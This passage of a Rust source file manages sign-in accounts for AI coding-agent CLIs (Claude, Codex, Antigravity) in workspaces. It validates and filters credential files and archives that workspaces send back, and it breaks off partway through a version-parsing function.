//! Agent accounts: a registry in the core, materialization in the workspace at session start, pinning. Three paths to models:
//! (A) proxy/gate — `*_BASE_URL` variables and a token; (B) the CLIs' own subscriptions — configuration directory files
//! (`CLAUDE_CONFIG_DIR/.credentials.json`, `CODEX_HOME/auth.json`) taken from a workspace where the owner has already signed
//! in; (C) API keys — `ANTHROPIC_API_KEY` / `OPENAI_API_KEY`. Metadata — kv `accounts.list`, secrets — scope `account:<id>`
//! (variables by name, files as `file:<name>`), the project default account — kv `accounts.default.<project>`.
use crate::service::Service;
use anyhow::{anyhow, bail, Result};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::{HashMap, HashSet};

pub const LIST_KEY: &str = "accounts.list";
/// Where account files are placed in the workspace (owner
/// coder).
pub const WS_DIR: &str = "/home/coder/.cloudos/accounts";
/// Where each account has been handed: kv `{ "<account id>": ["<project>", …] }`, written by `account_session_env` and by the seed (`handed_seed_running`), cleared
/// of a deleted project. A fresher copy of a sign-in is taken back only from the workspaces of these projects, and a limit hit an adapter reports is acted on only
/// for a project the account was handed to.
pub const HANDED_KEY: &str = "accounts_handed";
/// The projects whose workspace `handed_seed_running` has read into `HANDED_KEY`: kv `["<project>", …]`.
pub const HANDED_SEEDED_PROJECTS_KEY: &str = "accounts_handed_seeded_projects";
/// The flag of the first version of the seed, which ran once, for the workspaces running at that moment. Where it is
/// set and `HANDED_SEEDED_PROJECTS_KEY` is not, the projects in the map are the seeded ones (`handed_seeded_load`).
pub const HANDED_SEEDED_KEY: &str = "accounts_handed_seeded";
/// How long the first reading of a workspace's account directory is waited for; one that takes longer finishes in the
/// background and counts once it is done.
pub const HANDED_SEED_WAIT: std::time::Duration = std::time::Duration::from_secs(10);
/// A workspace whose reading failed is read again no sooner than this: whoever holds it can make every reading fail or
/// hang, and each one would hold up the session starts of every project.
pub const HANDED_SEED_RETRY: std::time::Duration = std::time::Duration::from_secs(120);
/// Account id → the projects it has been handed to.
pub type Handed = HashMap<String, Vec<String>>;

/// Add `project` to the projects account `id` has been handed to; false when it is there already.
pub fn handed_add(map: &mut Handed, id: &str, project: &str) -> bool {
    let ps = map.entry(id.to_string()).or_default();
    if ps.iter().any(|p| p == project) { return false }
    ps.push(project.to_string());
    ps.sort();
    true
}

/// The seed's reading of one workspace: the names listed in its account directory that are ids of existing accounts.
pub fn handed_seen(listing: &str, ids: &HashSet<String>) -> Vec<String> {
    let mut out: Vec<String> = listing.lines().map(str::trim).filter(|n| ids.contains(*n)).map(str::to_string).collect();
    out.sort();
    out.dedup();
    out
}

/// The store key of the `n`-th replaced copy of account file `name` (1 — the latest): `file:<name>.prev`, `.prev2`, ….
pub fn prev_key(name: &str, n: usize) -> String {
    if n == 1 { format!("file:{name}.prev") } else { format!("file:{name}.prev{n}") }
}

/// Drop `project` from every list of the map; true when it was in one.
pub fn handed_drop_project(map: &mut Handed, project: &str) -> bool {
    let mut changed = false;
    map.retain(|_, ps| { let n = ps.len(); ps.retain(|p| p != project); changed |= ps.len() != n; !ps.is_empty() });
    changed
}

/// One writer of `HANDED_KEY` and `HANDED_SEEDED_PROJECTS_KEY` at a time (read, change, write).
fn handed_lock() -> &'static std::sync::Mutex<()> {
    static L: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}
/// One seed at a time: it lists the running workspaces not seeded yet.
fn handed_seed_lock() -> &'static tokio::sync::Mutex<()> {
    static L: std::sync::OnceLock<tokio::sync::Mutex<()>> = std::sync::OnceLock::new();
    L.get_or_init(Default::default)
}
/// A reading of a workspace's account directory, by installation (its state directory) and project: under way, or
/// failed at this moment.
#[derive(Clone, Copy)]
enum SeedTry { Running, Failed(std::time::Instant) }
fn handed_seed_tries() -> &'static std::sync::Mutex<HashMap<(std::path::PathBuf, String), SeedTry>> {
    static T: std::sync::OnceLock<std::sync::Mutex<HashMap<(std::path::PathBuf, String), SeedTry>>> = std::sync::OnceLock::new();
    T.get_or_init(Default::default)
}

/// How far ahead of the core's clock a stamp written by a workspace may point (a refresh time, a file's mtime): clock
/// skew only. A stamp beyond it is not believed.
pub const STAMP_SKEW_SECS: u64 = 600;
/// How far ahead the expiry of a Claude sign-in (`claudeAiOauth.expiresAt`) may point. The copy with the latest stamp
/// wins, so a workspace the account was handed to could otherwise pin its own copy over every legitimate refresh for as
/// long as the expiry it writes; the core's own flows store `expires_in` of the token answer — hours.
pub const CLAUDE_EXPIRY_AHEAD_MAX_SECS: u64 = 7 * 86_400;
/// How far ahead the `exp` of a token inside a sign-in file (the access token of a Codex sign-in) may point: a ChatGPT
/// access token lives days.
pub const JWT_EXP_AHEAD_MAX_SECS: u64 = 60 * 86_400;
/// How many replaced copies of an account's sign-in file are kept (`file:<name>.prev`, `.prev2`, `.prev3`): a copy a
/// workspace planted can be rolled back from the store.
pub const PREV_COPIES: usize = 3;
/// The most values a sign-in file read from a workspace, or the payload of a token in it, may hold (`bounded_json`).
pub const LOGIN_JSON_NODES_MAX: usize = 2000;
/// The longest token string a sign-in file may carry (a ChatGPT id token runs to a few KiB).
const LOGIN_TOKEN_MAX: usize = 16 << 10;

/// The files of an Antigravity home directory the core carries between workspaces: the Google sign-in and the CLI's
/// own state. Everything else under the home directory — logs, caches, conversations, the CLI's `bin/` with
/// executables — stays in the workspace it was made in: the archive is unpacked into the HOME of agy in other
/// workspaces, and an executable carried along would run there. The list has not been tried on a live sign-in yet:
/// `CLOUDD_AGY_HOME_FILTER=off` in the core's environment brings back the archive of the whole `.gemini` without
/// `AGY_EXCLUDES`, unfiltered, until it has.
pub const AGY_KEEP: [&str; 4] = [
    ".gemini/antigravity-cli/antigravity-oauth-token",
    ".gemini/antigravity-cli/installation_id",
    ".gemini/antigravity-cli/jetski_state.pbtxt",
    ".gemini/antigravity-cli/jetbox_summaries_proto.pb",
];
/// The largest file of `AGY_KEEP` that is carried. The files kept are all that is ever held in memory while an archive is
/// cleaned: four of them at most.
const AGY_KEEP_MAX: u64 = 256 << 10;
/// The most entries an Antigravity archive may hold.
const AGY_ARCHIVE_ENTRIES_MAX: usize = 20_000;
/// How many bytes an Antigravity archive may unpack to while it is cleaned. Everything but the kept files streams past
/// unbuffered, so this bounds the time only: archives stored before the allow-list carry the whole `.gemini` of some
/// workspace, the CLI's `bin/` included (tens of MB).
const AGY_ARCHIVE_SCAN_MAX: u64 = 1 << 30;

/// The allow-list of `AGY_KEEP` is in force unless `CLOUDD_AGY_HOME_FILTER=off`.
pub fn agy_filter_on() -> bool {
    std::env::var("CLOUDD_AGY_HOME_FILTER").map(|v| v.trim() != "off").unwrap_or(true)
}

/// A reader that fails, rather than ends, once more than `left` bytes come through: an archive cut short at the cap would
/// otherwise read as a shorter, valid one.
struct Capped<R> { inner: R, left: u64 }
impl<R: std::io::Read> std::io::Read for Capped<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        if buf.is_empty() { return Ok(0) }
        let want = buf.len().min(usize::try_from(self.left.saturating_add(1)).unwrap_or(usize::MAX));
        let n = self.inner.read(&mut buf[..want])?;
        if n as u64 > self.left { return Err(std::io::Error::other(t!("the archive is over the limit"))) }
        self.left -= n as u64;
        Ok(n)
    }
}

/// The Antigravity home archive rebuilt from what a workspace packed: only regular files at the paths of `AGY_KEEP` (a
/// leading `./` is tolerated), each up to 256 KiB, mode 0600 in directories 0700, owner 1000:1000, the file's mtime
/// kept. Every other name, a directory, a symlink, a hardlink, a device, an absolute or `..` path, a path seen again —
/// is dropped. The entries are read raw: a GNU long name or a PAX header is an entry of its own, skipped like any
/// other, never gathered in memory; a kept path is short and stands in the header itself. Only the kept files are
/// buffered; the rest streams past within `AGY_ARCHIVE_SCAN_MAX` bytes unpacked and 20 000 entries. An archive without
/// the sign-in token is an error. Takes a second or so on a big archive: call it off the async workers
/// (`agy_clean_archive_blocking`).
pub fn agy_clean_archive(tgz: &[u8]) -> Result<Vec<u8>> {
    agy_clean_archive_within(tgz, AGY_ARCHIVE_SCAN_MAX, AGY_ARCHIVE_ENTRIES_MAX)
}

/// What is kept of a stored Antigravity archive (base64) a fresher one replaces: an archive stored before the
/// allow-list would otherwise stay in the store with the executables of some workspace, so it is kept cleaned — or not
/// at all when it cannot be cleaned. With `CLOUDD_AGY_HOME_FILTER=off`, as it is.
pub async fn agy_replaced_copy(old: String) -> Option<String> {
    if !agy_filter_on() { return Some(old) }
    let bytes = b64std_decode(old.trim())?;
    agy_clean_archive_blocking(bytes).await.ok().map(|(_, cleaned)| b64std(&cleaned))
}

/// `agy_clean_archive` on a blocking thread: the archive back, and the cleaned one.
pub async fn agy_clean_archive_blocking(tgz: Vec<u8>) -> Result<(Vec<u8>, Vec<u8>)> {
    let (tgz, cleaned) = tokio::task::spawn_blocking(move || { let c = agy_clean_archive(&tgz); (tgz, c) }).await.map_err(|e| anyhow!(said!("Antigravity archive: {e}")))?;
    Ok((tgz, cleaned?))
}

fn agy_clean_archive_within(tgz: &[u8], max_bytes: u64, max_entries: usize) -> Result<Vec<u8>> {
    use std::io::Read;
    let mut ar = tar::Archive::new(Capped { inner: flate2::read::GzDecoder::new(tgz), left: max_bytes });
    // (index in AGY_KEEP, mtime, content)
    let mut kept: Vec<(usize, u64, Vec<u8>)> = Vec::new();
    let mut seen = 0usize;
    for e in ar.entries().map_err(|e| anyhow!(said!("Antigravity archive: {e}")))?.raw(true) {
        let mut e = e.map_err(|e| anyhow!(said!("Antigravity archive: {e}")))?;
        seen += 1;
        if seen > max_entries { bail!(said!("Antigravity archive: more than {max_entries} entries")); }
        if e.header().entry_type() != tar::EntryType::Regular { continue }
        let at = { let raw = e.path_bytes(); let p: &[u8] = raw.strip_prefix(b"./").unwrap_or(&raw); AGY_KEEP.iter().position(|k| k.as_bytes() == p) };
        let Some(i) = at else { continue };
        if kept.iter().any(|(j, ..)| *j == i) || e.size() > AGY_KEEP_MAX { continue }
        let mtime = e.header().mtime().unwrap_or(0);
        let mut data = Vec::new();
        (&mut e).take(AGY_KEEP_MAX + 1).read_to_end(&mut data).map_err(|e| anyhow!(said!("Antigravity archive: {e}")))?;
        if data.len() as u64 > AGY_KEEP_MAX { continue }
        kept.push((i, mtime, data));
    }
    if !kept.iter().any(|(i, ..)| *i == 0) { bail!(said!("the Antigravity archive has no sign-in file {}", AGY_KEEP[0])); }
    kept.sort_by_key(|k| k.0);
    let newest = kept.iter().map(|k| k.1).max().unwrap_or(0);
    let mut b = tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default()));
    let header = |kind: tar::EntryType, mode: u32, mtime: u64, size: u64| { let mut h = tar::Header::new_gnu(); h.set_entry_type(kind); h.set_mode(mode); h.set_uid(1000); h.set_gid(1000); h.set_mtime(mtime); h.set_size(size); h };
    for dir in [".gemini/", ".gemini/antigravity-cli/"] { b.append_data(&mut header(tar::EntryType::Directory, 0o700, newest, 0), dir, std::io::empty())?; }
    for (i, mtime, data) in &kept { b.append_data(&mut header(tar::EntryType::Regular, 0o600, *mtime, data.len() as u64), AGY_KEEP[*i], data.as_slice())?; }
    Ok(b.into_inner()?.finish()?)
}

/// A stamp a workspace reports (seconds, fractions dropped): one more than `STAMP_SKEW_SECS` ahead of `now` is not
/// believed and counts as none.
pub fn stamp_from_workspace(out: &str, now: u64) -> u64 {
    let t = out.trim().split('.').next().and_then(|t| t.parse::<u64>().ok()).unwrap_or(0);
    if t > now.saturating_add(STAMP_SKEW_SECS) { 0 } else { t }
}

/// What the core makes of a copy of a sign-in file read from a workspace.
#[derive(Debug, PartialEq)]
pub enum LoginCopy {
    /// Valid and newer than the best copy so far: its stamp.
    Fresher(u64),
    /// Valid, not newer.
    NotFresher,
    /// Not taken: the reason, for the log.
    Refused(String),
}

/// The token file of a provider the core takes back from a workspace; any other account file (Codex `config.toml`)
/// stays as stored.
pub fn login_file_of(provider: &str, name: &str) -> bool {
    matches!((provider, name), ("claude" | "anthropic", ".credentials.json") | ("codex" | "openai", "auth.json"))
}

/// `v[ptr]` is a string of at most `max` bytes, non-empty when `required`; absent or null is fine unless `required`.
fn login_str<'a>(v: &'a Value, ptr: &str, max: usize, required: bool) -> std::result::Result<Option<&'a str>, String> {
    match v.pointer(ptr) {
        None | Some(Value::Null) if !required => Ok(None),
        Some(Value::String(s)) if s.len() <= max && !(required && s.is_empty()) => Ok(Some(s)),
        _ => Err(said!("{ptr}: there is no string of an allowed length").into()),
    }
}

/// The shape a sign-in file must have — what the sign-in flows of this file store and the CLIs read: the fields that
/// matter are there with sane types and lengths; other keys are left alone.
pub fn login_shape(provider: &str, v: &Value) -> std::result::Result<(), String> {
    if !v.is_object() { return Err(said!("not a JSON object").into()) }
    match provider {
        "claude" | "anthropic" => {
            if !v.get("claudeAiOauth").map(Value::is_object).unwrap_or(false) { return Err(said!("there is no object claudeAiOauth").into()) }
            login_str(v, "/claudeAiOauth/accessToken", LOGIN_TOKEN_MAX, true)?;
            login_str(v, "/claudeAiOauth/refreshToken", LOGIN_TOKEN_MAX, false)?;
            if v.pointer("/claudeAiOauth/expiresAt").and_then(Value::as_u64).is_none() { return Err(said!("/claudeAiOauth/expiresAt: not a number").into()) }
            if let Some(s) = v.pointer("/claudeAiOauth/scopes").filter(|s| !s.is_null()) {
                if !s.as_array().map(|a| a.len() <= 64 && a.iter().all(|x| x.as_str().map(|x| x.len() <= 200).unwrap_or(false))).unwrap_or(false) { return Err(said!("/claudeAiOauth/scopes: not a list of strings").into()) }
            }
            Ok(())
        }
        "codex" | "openai" => {
            if !v.get("tokens").map(Value::is_object).unwrap_or(false) { return Err(said!("there is no object tokens").into()) }
            login_str(v, "/tokens/access_token", LOGIN_TOKEN_MAX, true)?;
            login_str(v, "/tokens/id_token", LOGIN_TOKEN_MAX, true)?;
            login_str(v, "/tokens/refresh_token", LOGIN_TOKEN_MAX, false)?;
            login_str(v, "/tokens/account_id", 200, false)?;
            login_str(v, "/last_refresh", 64, false)?;
            login_str(v, "/auth_mode", 64, false)?;
            login_str(v, "/OPENAI_API_KEY", LOGIN_TOKEN_MAX, false)?;
            Ok(())
        }
        other => Err(said!("there is no rule for the provider {other}").into()),
    }
}

/// The stamp of a sign-in file (`login_stamp`) if the times in it are believable: a Codex `last_refresh` no later than
/// now (give or take clock skew), a Claude `expiresAt` no further than `CLAUDE_EXPIRY_AHEAD_MAX_SECS`, the `exp` of a
/// Codex access token no further than `JWT_EXP_AHEAD_MAX_SECS`.
pub fn login_stamp_checked(provider: &str, v: &Value, now: u64) -> std::result::Result<u64, String> {
    match provider {
        "claude" | "anthropic" => {
            if v.pointer("/claudeAiOauth/expiresAt").and_then(Value::as_u64).map(|ms| ms / 1000).unwrap_or(0) > now.saturating_add(CLAUDE_EXPIRY_AHEAD_MAX_SECS) { return Err(said!("the token expires more than {} days ahead", CLAUDE_EXPIRY_AHEAD_MAX_SECS / 86_400).into()) }
        }
        "codex" | "openai" => {
            if let Some(s) = v.get("last_refresh").and_then(Value::as_str) {
                match parse_rfc3339_utc(s) { None => return Err(said!("last_refresh is not a date").into()), Some(t) if t > now.saturating_add(STAMP_SKEW_SECS) => return Err(said!("last_refresh is in the future").into()), _ => {} }
            }
            let exp = v.pointer("/tokens/access_token").and_then(Value::as_str).and_then(|t| jwt_claims(t).get("exp").and_then(Value::as_u64)).unwrap_or(0);
            if exp > now.saturating_add(JWT_EXP_AHEAD_MAX_SECS) { return Err(said!("the token's exp is more than {} days ahead", JWT_EXP_AHEAD_MAX_SECS / 86_400).into()) }
        }
        _ => {}
    }
    Ok(login_stamp(provider, v))
}

/// The ChatGPT account a Codex sign-in file belongs to: `tokens.account_id`, else the claim of its id token.
fn codex_account_of(v: &Value) -> Option<String> {
    v.pointer("/tokens/account_id").and_then(Value::as_str).filter(|s| !s.is_empty()).map(str::to_string)
        .or_else(|| v.pointer("/tokens/id_token").and_then(Value::as_str).and_then(|t| codex_id_claims(t).1))
}

/// Whether a copy of a sign-in file from a workspace replaces the stored one. Everything in it is chosen by whoever
/// holds that workspace, so it must have the provider's shape and believable times, and a Codex copy must be of the same
/// ChatGPT account and carry the same API key field as the stored one; then it wins only by a stamp above `best` (the
/// stored copy's or the best candidate's so far).
pub fn judge_login_copy(provider: &str, stored: &Value, best: u64, cand: &Value, now: u64) -> LoginCopy {
    if let Err(e) = login_shape(provider, cand) { return LoginCopy::Refused(e) }
    let stamp = match login_stamp_checked(provider, cand, now) { Ok(s) => s, Err(e) => return LoginCopy::Refused(e) };
    if matches!(provider, "codex" | "openai") {
        // stricter than "both carry one": a copy that drops the account id of the stored one is refused too
        if let Some(own) = codex_account_of(stored) { if codex_account_of(cand).as_deref() != Some(own.as_str()) { return LoginCopy::Refused(t!("another ChatGPT account").into()) } }
        let key = |v: &Value| v.get("OPENAI_API_KEY").filter(|k| !k.is_null()).cloned();
        if key(stored) != key(cand) { return LoginCopy::Refused(t!("OPENAI_API_KEY does not match the stored one").into()) }
    }
    if stamp > best { LoginCopy::Fresher(stamp) } else { LoginCopy::NotFresher }
}

/// Model ids from a workspace's `agy models` as the core keeps them: at most 200, each up to 120 characters of
/// `[A-Za-z0-9._:/-]`.
pub fn sane_agy_models(ids: Vec<String>) -> Vec<String> {
    ids.into_iter().filter(|m| !m.is_empty() && m.len() <= 120 && m.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | ':' | '/' | '-'))).take(200).collect()
}

/// Why the core no longer refreshes a sign-in: `expired` — the refresh token's own time ran out; `revoked` — the
/// provider no longer knows it (revoked, or used elsewhere: refresh tokens are single-use). Only a new sign-in of the
/// same identity renews the account.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize, Default)]
pub struct NeedsLogin {
    pub reason: String,
    pub at: String,
    pub message: String,
    /// Which refresh token was refused (`token_mark`): while the store still has it, the mark stands, even if the access token of the
    /// same sign-in goes on working to its end (limits.rs `login_works`). Never shown to the browser
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub token: Option<String>,
}
impl NeedsLogin {
    /// What the mark says, in the language of whoever asks: it stands for days, and its own words are of the one it was made in.
    pub fn said(&self) -> crate::i18n::Said { crate::limits::RefreshRefusal::of(&self.reason).map_or_else(|| self.message.clone().into(), |r| r.said()) }
}

#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct Account {
    pub id: String,
    /// `claude` | `codex` | `anthropic` | `openai` | `openrouter` | … — whose access
    /// this is
    pub provider: String,
    /// `subscription` (CLI files) | `api_key` | `proxy` (address and token, incl. the
    /// project gate)
    pub kind: String,
    pub label: String,
    pub created_at: String,
    #[serde(default)]
    pub env_keys: Vec<String>,
    #[serde(default)]
    pub files: Vec<String>,
    #[serde(default)]
    pub imported_from: Option<String>,
    /// Antigravity: timestamp of the agy home directory files in the archive — to take the fresher copy from the workspace
    #[serde(default)]
    pub stamp: u64,
    /// Antigravity: native models (`agy models` under the account's home directory) — the list for the
    /// composer
    #[serde(default)]
    pub models: Vec<String>,
    /// In the auto-switch pool: on a limit hit the session moves to the next pool account of the same provider
    #[serde(default)]
    pub pool: bool,
    /// Who signed in: Claude — `<organization uuid>/<account uuid>`, Codex — `<ChatGPT account id>/<user id>`. A
    /// sign-in of the same provider and identity renews this account instead of adding a second one. The browser
    /// gets only `has_identity` (`Account::public`).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub identity: Option<String>,
    /// The sign-in is dead and the core no longer tries to refresh it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub needs_login: Option<NeedsLogin>,
    /// Since when it is unknown whether the sign-in still works: a refresh got no answer, and the provider may have
    /// used the refresh token all the same. The core does not refresh it by itself until a reading of the limits
    /// succeeds; a reading the owner forces tries once more.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub login_unknown: Option<String>,
    /// Only in the answer to a sign-in: it renewed this account rather than adding one. Never stored.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub renewed: bool,
}

impl Account {
    /// The account as the browser gets it: the identity only as `has_identity`.
    pub fn public(&self) -> Value {
        let mut v = serde_json::to_value(self).unwrap_or(Value::Null);
        if let Some(o) = v.as_object_mut() {
            o.remove("identity");
            o.insert("has_identity".into(), json!(self.identity.is_some()));
            if let (Some(n), Some(mark)) = (o.get_mut("needs_login").and_then(Value::as_object_mut), &self.needs_login) { n.remove("token"); n.insert("message".into(), json!(mark.said().now())); }
        }
        v
    }
}

/// The accounts that share a provider and an identity with an older one (the owner signed in twice before sign-ins
/// renewed accounts): id → the id of the oldest of them. Nothing is merged or deleted.
pub fn duplicates(list: &[Account]) -> HashMap<String, String> {
    // the list grows by appending: of two made within the same second the earlier in it is the older
    let made = |a: &Account| parse_rfc3339_utc(&a.created_at).unwrap_or(u64::MAX);
    let mut first: HashMap<(&str, &str), &Account> = HashMap::new();
    for a in list {
        let Some(ident) = a.identity.as_deref() else { continue };
        let e = first.entry((a.provider.as_str(), ident)).or_insert(a);
        if made(a) < made(e) { *e = a; }
    }
    list.iter().filter_map(|a| {
        let orig = first.get(&(a.provider.as_str(), a.identity.as_deref()?))?;
        (orig.id != a.id).then(|| (a.id.clone(), orig.id.clone()))
    }).collect()
}

/// One part of an identity as a provider or a workspace file names it: plain characters, at most 200.
fn identity_part(s: Option<&str>) -> Option<&str> {
    s.map(str::trim).filter(|s| !s.is_empty() && s.len() <= 200 && s.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':' | '@')))
}

/// The identity of a Claude sign-in: `<organization uuid>/<account uuid>`; none without the account uuid.
pub fn claude_identity(org: Option<&str>, account: Option<&str>) -> Option<String> {
    let acc = identity_part(account)?;
    Some(format!("{}/{acc}", identity_part(org).unwrap_or("")))
}

/// The identity of a ChatGPT sign-in from its id token: `<chatgpt_account_id>/<chatgpt_user_id, else sub>`.
pub fn codex_identity(id_token: &str) -> Option<String> {
    let claims = jwt_claims(id_token);
    let auth = claims.get("https://api.openai.com/auth");
    let account = identity_part(auth.and_then(|a| a.get("chatgpt_account_id")).and_then(Value::as_str))?;
    let user = identity_part(auth.and_then(|a| a.get("chatgpt_user_id")).and_then(Value::as_str)).or_else(|| identity_part(claims.get("sub").and_then(Value::as_str)))?;
    Some(format!("{account}/{user}"))
}

/// The identity of a Codex `auth.json` (its id token).
pub fn codex_identity_of_file(auth_json: &str) -> Option<String> {
    let v = crate::agentd::bounded_json(auth_json.as_bytes(), LOGIN_JSON_NODES_MAX).ok()?;
    codex_identity(v.pointer("/tokens/id_token").and_then(Value::as_str)?)
}

/// The ChatGPT account and user an access token names in its own claims (`https://api.openai.com/auth`), unverified:
/// only the provider accepting the token makes them count (`codex_identity_verified`).
pub(crate) fn codex_access_claims(access_token: &str) -> (Option<String>, Option<String>) {
    let claims = jwt_claims(access_token);
    let auth = claims.get("https://api.openai.com/auth");
    let part = |k: &str| identity_part(auth.and_then(|a| a.get(k)).and_then(Value::as_str)).map(str::to_string);
    (part("chatgpt_account_id"), part("chatgpt_user_id"))
}

/// A sign-in file a workspace wrote (`account_import`), parsed within the budget of a sign-in and of the provider's
/// shape (`login_shape`): one that is not is not taken at all.
fn imported_login(provider: &str, project: &str, file: &str, text: &str) -> Result<Value> {
    let v = crate::agentd::bounded_json(text.as_bytes(), LOGIN_JSON_NODES_MAX).map_err(|e| anyhow!(said!("the sign-in file {file} in {project} cannot be used: {e}")))?;
    login_shape(provider, &v).map_err(|why| anyhow!(said!("the sign-in file {file} in {project} cannot be used: {why}")))?;
    Ok(v)
}

/// A label the core made itself (`claude · …`, `codex · …`), as opposed to one the owner gave.
fn label_is_auto(label: &str, provider: &str) -> bool {
    label.starts_with(&format!("{provider} · "))
}

/// A label the core made without the e-mail or the plan of the sign-in.
fn label_is_generic(label: &str) -> bool {
    crate::i18n::WORDS.before(label, "OAuth sign-in").is_some() || crate::i18n::WORDS.says(label, " · sign-in from ")
}

/// Account edit: name and the pool flag
#[derive(Debug, Deserialize, Default)]
pub struct AccountPatch {
    pub label: Option<String>,
    pub pool: Option<bool>,
}

#[derive(Debug, Deserialize)]
pub struct AccountCreate {
    pub provider: String,
    pub kind: String,
    pub label: String,
    #[serde(default)]
    pub env: HashMap<String, String>,
    #[serde(default)]
    pub files: HashMap<String, String>,
}

#[derive(Debug, Deserialize)]
pub struct AccountImport {
    /// `claude` | `codex` — take the sign-in files from the project workspace; `gate` — copy the variables of the
    /// project's llm grant
    pub provider: String,
    pub project: String,
    pub label: Option<String>,
    /// Configuration directory in the workspace signed in via `claude auth login` / `codex login
    /// --device-auth` (the sign-in terminal from "Agents"); without it — the regular ~/.claude and ~/.codex
    #[serde(default)]
    pub dir: Option<String>,
    /// The sign-in terminal of `dir`: its exit code and last lines explain a sign-in that failed. Without it
    /// — the terminal `account_login` recorded for the directory.
    #[serde(default)]
    pub pty: Option<String>,
}

/// What is left out of the agy home directory archive: logs, caches, conversations, crashes, bundled plugins,
/// updates, databases.
pub const AGY_EXCLUDES: &[&str] = &[".gemini/antigravity-cli/log", ".gemini/antigravity-cli/cache", ".gemini/antigravity-cli/conversations", ".gemini/antigravity-cli/crashes", ".gemini/antigravity-cli/builtin", ".gemini/antigravity-cli/updater", ".gemini/antigravity-cli/brain", ".gemini/antigravity-cli/implicit", ".gemini/config", "*.db", "*.db-wal", "*.db-shm", "*.log"];

/// Google link from the agy terminal text: the TUI draws it wrapped — join from `https://accounts.google.com/` up to an
/// empty line or a hint ("Copy and paste", "If you aren", "→"), removing all spaces and line breaks.
pub fn agy_link_from(text: &str) -> Option<String> {
    let i = text.rfind("https://accounts.google.com/")?;
    let tail = &text[i..];
    let mut end = tail.len();
    for marker in ["\n\n", "Copy and paste", "If you aren", "→", "Click here"] { if let Some(j) = tail.find(marker) { if j < end { end = j; } } }
    let raw: String = tail[..end].chars().filter(|c| !c.is_whitespace()).collect();
    if raw.contains("redirect_uri") && raw.contains("state=") { Some(raw) } else { None }
}

/// Parsing `agy models`: lines "id<TAB>name"; without a sign-in the CLI answers "Please sign in" — the
/// list is empty.
pub fn parse_agy_models(out: &str) -> Vec<String> {
    out.lines().filter_map(|l| { let mut it = l.split('\t'); let id = it.next()?.trim(); let name = it.next()?; if id.is_empty() || name.trim().is_empty() || id.contains(' ') { None } else { Some(id.to_string()) } }).collect()
}

/// Variables the project gate sets via env.sh: a subscription or key account must unset them, otherwise the CLI goes to the
/// gate.
fn gate_vars(provider: &str) -> &'static [&'static str] {
    match provider {
        "claude" | "anthropic" => &["ANTHROPIC_BASE_URL", "ANTHROPIC_AUTH_TOKEN", "ANTHROPIC_API_KEY"],
        "codex" | "openai" => &["OPENAI_BASE_URL", "OPENAI_API_KEY"],
        "gemini" | "google" | "antigravity" => &["GEMINI_BASE_URL", "GEMINI_API_KEY", "GOOGLE_GEMINI_BASE_URL"],
        _ => &[],
    }
}

/// What the agent process gets: the account variables (+ the configuration directory for subscriptions) and
/// the list of ones to unset.
pub fn session_env(a: &Account, env: &HashMap<String, String>) -> (HashMap<String, String>, Vec<String>) {
    let mut out = env.clone();
    if !a.files.is_empty() {
        let dir = format!("{WS_DIR}/{}", a.id);
        match a.provider.as_str() {
            "claude" => { out.insert("CLAUDE_CONFIG_DIR".into(), dir); }
            "codex" => { out.insert("CODEX_HOME".into(), dir); }
            // Antigravity: all agy state lives under the home directory — the account directory is the process HOME
            "antigravity" => { out.insert("HOME".into(), dir); }
            _ => {}
        }
    }
    let unset = gate_vars(&a.provider).iter().filter(|k| !out.contains_key(**k)).map(|k| k.to_string()).collect();
    (out, unset)
}

/// The line a sign-in terminal prints with the version of its CLI (`login_terminal_cmd`).
pub const LOGIN_VERSION_MARK: &str = "[CLI version:";
/// How many of the last lines of a sign-in terminal a failed sign-in shows, and in how many characters at most.
pub const LOGIN_TAIL_LINES: usize = 12;
pub const LOGIN_TAIL_CHARS: usize = 1500;

/// The shell command of a sign-in terminal (`bash -lic`): the CLI under its own configuration directory `dir`. A
/// login shell reads the project's env.sh, so the gate's variables of the provider are unset first, as for a
/// conversation on an account (`session_env`). The CLI's version is printed after it, and the terminal exits with the
/// CLI's own exit code — after a short pause, so that the last lines reach the page.
pub fn login_terminal_cmd(provider: &str, dir: &str) -> Option<String> {
    let (var, hello, run, bin, bye) = match provider {
        "claude" => ("CLAUDE_CONFIG_DIR", t!("Claude sign-in: open the link below on any device, sign in and paste the code here."), "claude auth login", "claude", t!("close the window — the sign-in will be imported")),
        "codex" => ("CODEX_HOME", t!("Codex sign-in: open the link below on any device and enter the code."), "codex login --device-auth", "codex", t!("close the window — the sign-in will be imported")),
        // Antigravity: Google OAuth in agy itself under a home directory of its own; the core watches the sign-in
        // (`agy_login_watch`)
        "antigravity" => ("HOME", t!("Antigravity sign-in: choose “Google OAuth”, open the link on any device, sign in and paste the authorization code into the field under the terminal. The sign-in is detected by itself."), "agy", "agy", t!("close the window")),
        _ => return None,
    };
    let d = crate::service::shell_quote(dir);
    let unset = gate_vars(provider).join(" ");
    let (hello, bye) = (crate::service::shell_quote(hello), crate::service::shell_quote(bye));
    Some(format!("mkdir -p {d} && export {var}={d} && unset {unset} && echo {hello} && {run}; rc=$?; echo; echo \"{LOGIN_VERSION_MARK} $({bin} --version 2>/dev/null | head -n 1)]\"; echo \"[exit: $rc] \"{bye}; sleep 1; exit $rc"))
}

/// The CLI version a sign-in terminal printed (`LOGIN_VERSION_MARK`): the first word of `--version` that starts with a
/// digit ("2.1.284 (Claude Code)" → 2.1.284, "codex-cli 0.158.0" → 0.158.0), if it printed a sane one.
pub fn login_version(text: &str) -> Option<String> {
    let line = text.lines().rev().find_map(|l| l.trim().strip_prefix(LOGIN_VERSION_MARK))?.trim().trim_end_matches(']');
    let v = line.split_whitespace().map(|w| w.trim_start_matches('v')).find(|w| w.starts_with(|c: char| c.is_ascii_digit()))?;
